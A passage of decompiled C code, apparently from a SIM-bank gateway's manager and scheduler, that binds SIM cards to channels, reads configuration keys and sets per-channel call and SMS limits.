  while( true ) {
    if (local_c == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_c);
    if (*(int *)(iVar1 + 0x28) == param_2) break;
    local_c = datalist_next(local_c);
  }
  dlog(0,"module_reboot","manager.c",0x341,"cli %d module reboot",*(undefined4 *)(iVar1 + 0x28));
  send_ctl_msg(iVar1,0x3d,0,0,1);
  cli_expiry(iVar1);
  return;
}



/* FUNCTION server_setting @ 0805150c */

void server_setting(int param_1)

{
  uint16_t uVar1;
  int iVar2;
  undefined4 *puVar3;
  int local_9c;
  undefined4 local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  char *local_18;
  char *local_14;
  char *local_10;
  ulong local_c;
  
  local_9c = 0x80;
  local_c = 0xdade;
  local_18 = (char *)app_getopt("server",0);
  if (local_18 == (char *)0x0) {
    local_18 = "127.0.0.1";
  }
  local_10 = strchr(local_18,0x3a);
  if (local_10 != (char *)0x0) {
    local_c = strtoul(local_10 + 1,(char **)0x0,0);
    *local_10 = '\0';
  }
  local_14 = (char *)app_getopt(&DAT_0806a590,0);
  if (local_14 != (char *)0x0) {
    local_c = strtoul(local_14,(char **)0x0,0);
  }
  dlog(0,"server_setting","manager.c",0x35d,"manager svr=%s port=%d",local_18,local_c);
  puVar3 = &local_98;
  for (iVar2 = local_9c; iVar2 != 0; iVar2 = iVar2 + -1) {
    *(undefined1 *)puVar3 = 0;
    puVar3 = (undefined4 *)((int)puVar3 + 1);
  }
  iVar2 = sock_aton(local_18,&local_98,&local_9c);
  if (iVar2 == 0) {
    *(undefined4 *)(param_1 + 0xc) = local_98;
    *(undefined4 *)(param_1 + 0x10) = local_94;
    *(undefined4 *)(param_1 + 0x14) = local_90;
    *(undefined4 *)(param_1 + 0x18) = local_8c;
    *(int *)(param_1 + 0x1c) = local_9c;
    uVar1 = htons((uint16_t)local_c);
    *(uint16_t *)(param_1 + 0xe) = uVar1;
    manager_startup(param_1);
    start_timer(*(undefined4 *)(param_1 + 8),0xffffffff);
  }
  return;
}



/* FUNCTION local_schedule_create @ 080516ad */

void local_schedule_create(undefined4 *param_1)

{
  byte *pbVar1;
  char *pcVar2;
  ulong uVar3;
  int iVar4;
  byte *pbVar5;
  bool bVar6;
  bool bVar7;
  char *local_3c;
  ulong local_38;
  uint local_30;
  int local_2c;
  ulong local_28;
  ulong local_24;
  uint local_1c;
  int local_18;
  uint local_14;
  
  local_2c = 0xa8c0;
  local_28 = 0x3c;
  local_24 = 0;
  local_14 = 0;
  pbVar1 = (byte *)getsyscfg("SMB_MODE");
  bVar6 = false;
  bVar7 = pbVar1 == (byte *)0x0;
  if (!bVar7) {
    iVar4 = 4;
    pbVar5 = &DAT_0806a5b5;
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar6 = *pbVar1 < *pbVar5;
      bVar7 = *pbVar1 == *pbVar5;
      pbVar1 = pbVar1 + 1;
      pbVar5 = pbVar5 + 1;
    } while (bVar7);
    if ((!bVar6 && !bVar7) == bVar6) {
      local_scheduler = 1;
      clean_all_machines_info();
      local_1c = 1;
      while( true ) {
        local_30 = 0;
        local_38 = 0;
        local_3c = (char *)0x0;
        if (8 < (int)local_1c) break;
        pcVar2 = (char *)get_syscfg("M%d_ID",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_38 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_AID",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_30 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_LINE",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_24 = strtoul(pcVar2,(char **)0x0,0);
        }
        pcVar2 = (char *)get_syscfg("M%d_KEY",local_1c);
        if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
          local_3c = pcVar2;
        }
        if ((local_38 == 0) || (local_3c == (char *)0x0)) {
          local_14 = local_14 + local_24;
        }
        else {
          for (local_18 = 1; local_18 < (int)(local_24 + 1); local_18 = local_18 + 1) {
            local_14 = local_14 + 1;
            dev_update(*param_1,local_38 * 100 + local_18,1,local_30 & 0xffff,local_14 & 0xffff,2,0,
                       0,0xffffffff,1,0,0,0,0,0xffffffff,local_3c);
          }
        }
        local_1c = local_1c + 1;
      }
      pcVar2 = (char *)getsyscfg("SCHE_SMB_ID");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_38 = strtoul(pcVar2,(char **)0x0,0);
      }
      pcVar2 = (char *)getsyscfg("SCHE_SMB_KEY");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_3c = pcVar2;
      }
      for (local_1c = 1; (int)local_1c < 0x21; local_1c = local_1c + 1) {
        dev_update(*param_1,local_38 * 100 + local_1c,1,1,local_1c & 0xffff,1,0,0,0xffffffff,1,0,0,0
                   ,0,0xffffffff,local_3c);
      }
      pcVar2 = (char *)getsyscfg("WORK_INT");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        uVar3 = strtoul(pcVar2,(char **)0x0,0);
        local_2c = uVar3 * 0x3c;
      }
      pcVar2 = (char *)getsyscfg("SLEEP_INT");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        local_28 = strtoul(pcVar2,(char **)0x0,0);
      }
      pcVar2 = (char *)getsyscfg("RD_IMEI");
      if ((pcVar2 != (char *)0x0) && (*pcVar2 != '\0')) {
        strtoul(pcVar2,(char **)0x0,0);
      }
      pbVar1 = (byte *)getsyscfg("SCHE_MODE");
      bVar6 = false;
      bVar7 = pbVar1 == (byte *)0x0;
      if (!bVar7) {
        iVar4 = 6;
        pbVar5 = (byte *)"fixed";
        do {
          if (iVar4 == 0) break;
          iVar4 = iVar4 + -1;
          bVar6 = *pbVar1 < *pbVar5;
          bVar7 = *pbVar1 == *pbVar5;
          pbVar1 = pbVar1 + 1;
          pbVar5 = pbVar5 + 1;
        } while (bVar7);
        if ((!bVar6 && !bVar7) == bVar6) {
          sche_mode = 1;
        }
      }
      if (sche_mode == 0) {
        group_schedule_update(*param_1,1,0,local_2c,local_28,0);
      }
    }
  }
  return;
}



/* FUNCTION manager_create @ 08051bbe */

undefined4 * manager_create(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *local_1c;
  
  local_1c = malloc(0x20);
  if (local_1c == (undefined4 *)0x0) {
    logsyserr(0,"manager_create","manager.c",0x3ae);
    local_1c = (undefined4 *)0x0;
  }
  else {
    puVar3 = local_1c;
    for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    }
    *local_1c = param_1;
    uVar1 = socket_init(0xdad4);
    local_1c[1] = uVar1;
    if ((int)local_1c[1] < 0) {
      free(local_1c);
      dlog(0,"manager_create","manager.c",0x3b6,"listen sock failed!: %m");
      local_1c = (undefined4 *)0x0;
    }
    else {
      register_sock(local_1c[1],1,local_1c,manager_callback);
      uVar1 = _create_timer(60000,local_1c,manager_keep_alive,"manager_keep_alive");
      local_1c[2] = uVar1;
      server_setting(local_1c);
      local_schedule_create(local_1c);
      send_sys_state(local_1c,0,0,0,"smb_scheduler start");
    }
  }
  return local_1c;
}



/* FUNCTION set_sim_state @ 08051d2a */

void set_sim_state(uint param_1,undefined4 param_2)

{
  char local_28 [32];
  uint local_8;
  
  local_8 = param_1 % 100;
  sprintf(local_28,"S%d_OL",local_8);
  setsyscfg(local_28,param_2);
  return;
}



/* FUNCTION set_binding_info @ 08051d86 */

void set_binding_info(uint param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char local_4c [32];
  char local_2c [32];
  uint local_c;
  
  pcVar2 = local_4c;
  for (iVar1 = 8; iVar1 != 0; iVar1 = iVar1 + -1) {
    pcVar2[0] = '\0';
    pcVar2[1] = '\0';
    pcVar2[2] = '\0';
    pcVar2[3] = '\0';
    pcVar2 = pcVar2 + 4;
  }
  local_c = param_1 % 100;
  sprintf(local_2c,"S%d_B",local_c);
  if (param_2 != 0) {
    sprintf(local_4c,"%d",param_2);
  }
  setsyscfg(local_2c,local_4c);
  return;
}



/* FUNCTION set_module_state @ 08051e1b */

void set_module_state(uint param_1,undefined4 param_2)

{
  char local_28 [32];
  uint local_8;
  
  local_8 = param_1 % 100;
  sprintf(local_28,"S%d_L",local_8);
  setsyscfg(local_28,param_2);
  return;
}



/* FUNCTION clean_all_machines_info @ 08051e77 */

void clean_all_machines_info(void)

{
  char local_28 [32];
  int local_8;
  
  for (local_8 = 1; local_8 < 0x81; local_8 = local_8 + 1) {
    sprintf(local_28,"S%d_B",local_8);
    setsyscfg(local_28,&DAT_0806a681);
    sprintf(local_28,"S%d_L",local_8);
    setsyscfg(local_28,&DAT_0806a682);
  }
  return;
}



/* FUNCTION fixed_binding @ 08051eef */

void fixed_binding(int param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int local_18;
  int local_14;
  
  local_14 = 0;
  local_18 = datalist_first(*(undefined4 *)(param_1 + 0xc));
  do {
    if (local_18 == 0) {
LAB_08051f8c:
      local_18 = datalist_first(*(undefined4 *)(param_1 + 0x10));
      while( true ) {
        if (local_18 == 0) {
          return;
        }
        iVar2 = datalist_itdata(local_18);
        if ((param_3 != 0) && (*(int *)(iVar2 + 4) == param_3)) break;
        if ((param_3 == 0) && (*(int *)(iVar2 + 4) == local_14)) {
          iVar1 = *(int *)(iVar2 + 0x14);
          *(undefined4 *)(iVar2 + 0x14) = 0;
          if (iVar1 == 0) {
            return;
          }
          cli_update(param_1,0,2);
          return;
        }
        local_18 = datalist_next(local_18);
      }
      iVar1 = *(int *)(iVar2 + 0x14);
      *(int *)(iVar2 + 0x14) = param_2;
      if (iVar1 == param_2) {
        return;
      }
      cli_update(param_1,param_3,2);
      return;
    }
    iVar2 = datalist_itdata(local_18);
    if (*(int *)(iVar2 + 4) == param_2) {
      if (param_3 == 0) {
        local_14 = *(int *)(iVar2 + 0x14);
      }
      iVar1 = *(int *)(iVar2 + 0x14);
      *(int *)(iVar2 + 0x14) = param_3;
      if (iVar1 != param_3) {
        cli_update(param_1,param_2,1);
      }
      goto LAB_08051f8c;
    }
    local_18 = datalist_next(local_18);
  } while( true );
}



/* FUNCTION _scheduler @ 08052068 */

void _scheduler(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_a0;
  int local_9c;
  int local_8c;
  int local_88;
  int local_78;
  int local_74;
  int local_64;
  int local_60;
  int local_5c;
  int *local_50;
  uint local_4c;
  int local_44;
  undefined4 local_40;
  undefined4 local_3c;
  int local_30;
  undefined4 local_2c;
  undefined4 local_28;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_64 = datalist_first(*(undefined4 *)(param_1 + 8));
LAB_080537a7:
  if (local_64 == 0) {
    return;
  }
  piVar2 = (int *)datalist_itdata(local_64);
  iVar3 = get_group_by_id((short)piVar2[0xb]);
  if (((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x18] == 0)) &&
      ((piVar2[0x1a] == 0 && ((short)piVar2[0xb] != 0)))) && (*(char *)((int)piVar2 + 0xb2) == '\0')
     ) {
    local_50 = (int *)0x0;
    local_4c = 0;
    for (local_60 = datalist_first(*(undefined4 *)(param_1 + 4)); local_60 != 0;
        local_60 = datalist_next(local_60)) {
      piVar4 = (int *)datalist_itdata(local_60);
      if ((((piVar4[0x18] == 0) && (piVar4[0x1a] == 0)) &&
          (((short)piVar4[0xb] == (short)piVar2[0xb] &&
           ((((char)piVar4[0x24] != '\0' && (piVar4[0x1f] != 0)) && (piVar4[0x21] != 0)))))) &&
         (((*(short *)((int)piVar2 + 0x2e) == 0 && ((int *)piVar2[0x19] != piVar4)) ||
          ((short)piVar4[0x27] != *(short *)((int)piVar2 + 0x2e))))) {
        if (local_50 == (int *)0x0) {
          local_4c = piVar4[0x28];
          local_50 = piVar4;
        }
        else if ((uint)piVar4[0x28] < local_4c) {
          local_50 = piVar4;
        }
      }
    }
    if (local_50 == (int *)0x0) {
      if (((piVar2[0x19] != 0) && (*(int *)(piVar2[0x19] + 0x7c) != 0)) &&
         ((*(int *)(piVar2[0x19] + 0x84) != 0 && (*(int *)(piVar2[0x19] + 0x60) == 0)))) {
        for (local_5c = datalist_first(*(undefined4 *)(param_1 + 8)); local_5c != 0;
            local_5c = datalist_next(local_5c)) {
          piVar4 = (int *)datalist_itdata(local_5c);
          if ((((((piVar4 != piVar2) && (piVar4[0x18] == 0)) && (piVar4[0x19] != 0)) &&
               ((piVar2[0x19] != piVar4[0x19] && (*(int *)(piVar4[0x19] + 0x60) == 0)))) &&
              ((*(char *)(piVar4[0x19] + 0x90) != '\0' &&
               ((*(int *)(piVar4[0x19] + 0x7c) != 0 && (*(int *)(piVar4[0x19] + 0x84) != 0)))))) &&
             ((piVar4[0x1a] == 0 &&
              (((short)piVar4[0xb] == (short)piVar2[0xb] &&
               (((*(short *)((int)piVar2 + 0x2e) != 0 &&
                 (*(short *)((int)piVar4 + 0x2e) != *(short *)((int)piVar2 + 0x2e))) ||
                (*(short *)((int)piVar2 + 0x2e) == 0)))))))) {
            if ((piVar4[0x19] != 0) && (piVar2[0x19] != 0)) {
              piVar2[0x1a] = 0;
              piVar2[0x18] = piVar4[0x19];
              *(undefined4 *)(piVar2[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar2[0x18] + 0x60) = piVar2;
              *(undefined2 *)(piVar2[0x18] + 0x9c) = *(undefined2 *)((int)piVar2 + 0x2e);
              *(int *)(piVar2[0x18] + 0xa0) = *(int *)(piVar2[0x18] + 0xa0) + 1;
              *(undefined1 *)(piVar2 + 0x29) = *(undefined1 *)(piVar2[0x18] + 0xa4);
              if (0xfffffff0 < *(uint *)(piVar2[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar2[0xb]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x1a] = 0;
              piVar4[0x18] = piVar2[0x19];
              *(undefined4 *)(piVar4[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar4[0x18] + 0x60) = piVar4;
              *(undefined2 *)(piVar4[0x18] + 0x9c) = *(undefined2 *)((int)piVar4 + 0x2e);
              *(int *)(piVar4[0x18] + 0xa0) = *(int *)(piVar4[0x18] + 0xa0) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar4[0xb]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x29) = *(undefined1 *)(piVar4[0x18] + 0xa4);
              piVar2[0x19] = piVar2[0x18];
              piVar4[0x19] = piVar4[0x18];
              send_binding_state2(piVar2,1);
              send_binding_state2(piVar4,1);
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x1e);
              if (local_scheduler != 0) {
                set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
                set_binding_info(*(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10]);
              }
              if (local_scheduler != 0) {
                set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
              }
              if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
                dlog(0,"_scheduler","scheduler.c",0x9f,"cli%d imei=%s",piVar2[10],
                     *(undefined4 *)(piVar2[0x18] + 0x58));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x08052dd3;
              }
              if ((char)piVar2[0x29] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_08052f07;
              }
              if ((char)piVar2[0x29] != '\x03') goto LAB_08052f07;
              if (*(int *)(piVar2[0x18] + 0x58) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x08052e96;
              }
              if (*(int *)(piVar2[0x18] + 0x58) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_08052f07;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x1a] = 0;
      local_50[0x1a] = 0;
      send_sys_state(*(undefined4 *)(*local_50 + 0x14),(short)local_50[0xb],local_50[10],0,
                     "SIM sleep 0");
      local_50[0x18] = (int)piVar2;
      local_50[0x28] = local_50[0x28] + 1;
      if (0xfffffff0 < (uint)local_50[0x28]) {
        clear_sim_binding_count(param_1,(short)local_50[0xb]);
      }
      *(undefined2 *)(local_50 + 0x27) = *(undefined2 *)((int)piVar2 + 0x2e);
      piVar2[0x18] = (int)local_50;
      piVar2[0x19] = (int)local_50;
      *(char *)(piVar2 + 0x29) = (char)local_50[0x29];
      send_binding_state2(piVar2,1);
      send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)local_50[0xb],local_50[10],piVar2[10],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
        set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
      }
      if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
        dlog(0,"_scheduler","scheduler.c",0x8c,"cli%d imei=%s",piVar2[10],
             *(undefined4 *)(piVar2[0x18] + 0x58));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x18] + 0x58);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        *(undefined1 *)((int)piVar2 + 0xb1) = 5;
      }
      else if ((char)piVar2[0x29] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x29] == '\x03') {
        if (*(int *)(piVar2[0x18] + 0x58) == 0) {
          if (*(int *)(piVar2[0x18] + 0x58) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x18] + 0x58);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_44 = -1;
      local_40 = 0xffffffff;
      local_3c = 0xffffffff;
      if (*(int *)(piVar2[0x18] + 0x98) != 0) {
        local_44 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
        local_40 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
        local_3c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
      }
      dlog(0,"_scheduler","scheduler.c",0x8c,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
           local_44,local_40,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89)
           ,(int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                      *(undefined4 *)(piVar2[0x18] + 0x80),local_44,local_40,
                      (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                      (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
      if (local_44 == -1) {
        local_a0 = -1;
      }
      else {
        local_a0 = local_44 / 0x3c;
      }
      if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
        local_9c = -1;
      }
      else {
        local_9c = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_9c,
                 local_a0,local_40,0,0,0);
      send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_3c,1);
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                         *(undefined4 *)(piVar2[0x18] + 0x84),local_3c);
    }
  }
  goto LAB_08053799;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08052e96:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  goto LAB_08052f07;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08052dd3:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  *(undefined1 *)((int)piVar2 + 0xb1) = 5;
LAB_08052f07:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_30 = -1;
  local_2c = 0xffffffff;
  local_28 = 0xffffffff;
  if (*(int *)(piVar2[0x18] + 0x98) != 0) {
    local_30 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
    local_2c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
    local_28 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
  }
  dlog(0,"_scheduler","scheduler.c",0x9f,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
       local_30,local_2c,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
       (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                  *(undefined4 *)(piVar2[0x18] + 0x80),local_30,local_2c,
                  (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                  (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
  if (local_30 == -1) {
    local_8c = -1;
  }
  else {
    local_8c = local_30 / 0x3c;
  }
  if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
    local_88 = -1;
  }
  else {
    local_88 = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_88,local_8c,
             local_2c,0,0,0);
  send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_28,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                     *(undefined4 *)(piVar2[0x18] + 0x84),local_28);
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x14
                );
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x1e
                );
  if (local_scheduler != 0) {
    set_module_state(*(undefined4 *)(piVar4[0x18] + 0x28),&DAT_0806a6a8);
  }
  if (((char)piVar4[0x29] == '\x02') && (*(int *)(piVar4[0x18] + 0x58) != 0)) {
    dlog(0,"_scheduler","scheduler.c",0x9f,"cli%d imei=%s",piVar4[10],
         *(undefined4 *)(piVar4[0x18] + 0x58));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x18] + 0x58);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    *(undefined1 *)((int)piVar4 + 0xb1) = 5;
  }
  else if ((char)piVar4[0x29] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x29] == '\x03') {
    if (*(int *)(piVar4[0x18] + 0x58) == 0) {
      if (*(int *)(piVar4[0x18] + 0x58) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x18] + 0x58);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_20 = -1;
  local_1c = 0xffffffff;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x18] + 0x98) != 0) {
    local_20 = *(int *)(*(int *)(piVar4[0x18] + 0x98) + 0x1c);
    local_1c = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x20);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x28);
  }
  dlog(0,"_scheduler","scheduler.c",0x9f,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[10],*(undefined4 *)(piVar4[0x18] + 0x7c),*(undefined4 *)(piVar4[0x18] + 0x80),
       local_20,local_1c,(int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
       (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x18] + 0x7c),
                  *(undefined4 *)(piVar4[0x18] + 0x80),local_20,local_1c,
                  (int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
                  (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b),1);
  if (local_20 == -1) {
    local_78 = -1;
  }
  else {
    local_78 = local_20 / 0x3c;
  }
  if (*(int *)(piVar4[0x18] + 0x7c) == -1) {
    local_74 = -1;
  }
  else {
    local_74 = *(int *)(piVar4[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),local_74,local_78,
             local_1c,0,0,0);
  send_limit_sms(piVar4,0x2e,*(undefined4 *)(piVar4[0x18] + 0x84),local_18,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),
                     *(undefined4 *)(piVar4[0x18] + 0x84),local_18);
LAB_08053799:
  local_64 = datalist_next(local_64);
  goto LAB_080537a7;
}



/* FUNCTION scheduler @ 080537bc */

void scheduler(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x1c));
  stop_timer(*(undefined4 *)(param_1 + 0x18));
  _scheduler(param_1);
  start_timer(*(undefined4 *)(param_1 + 0x1c),0xffffffff);
  start_timer(*(undefined4 *)(param_1 + 0x18),0xffffffff);
  dump_idle_cli(param_1);
  return;
}



/* FUNCTION scheduler_force @ 08053822 */

void scheduler_force(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_a0;
  int local_9c;
  int local_8c;
  int local_88;
  int local_78;
  int local_74;
  int local_64;
  int local_60;
  int local_5c;
  int *local_50;
  uint local_4c;
  int local_44;
  undefined4 local_40;
  undefined4 local_3c;
  int local_30;
  undefined4 local_2c;
  undefined4 local_28;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  stop_timer(*(undefined4 *)(param_1 + 0x1c));
  local_64 = datalist_first(*(undefined4 *)(param_1 + 8));
LAB_08054f13:
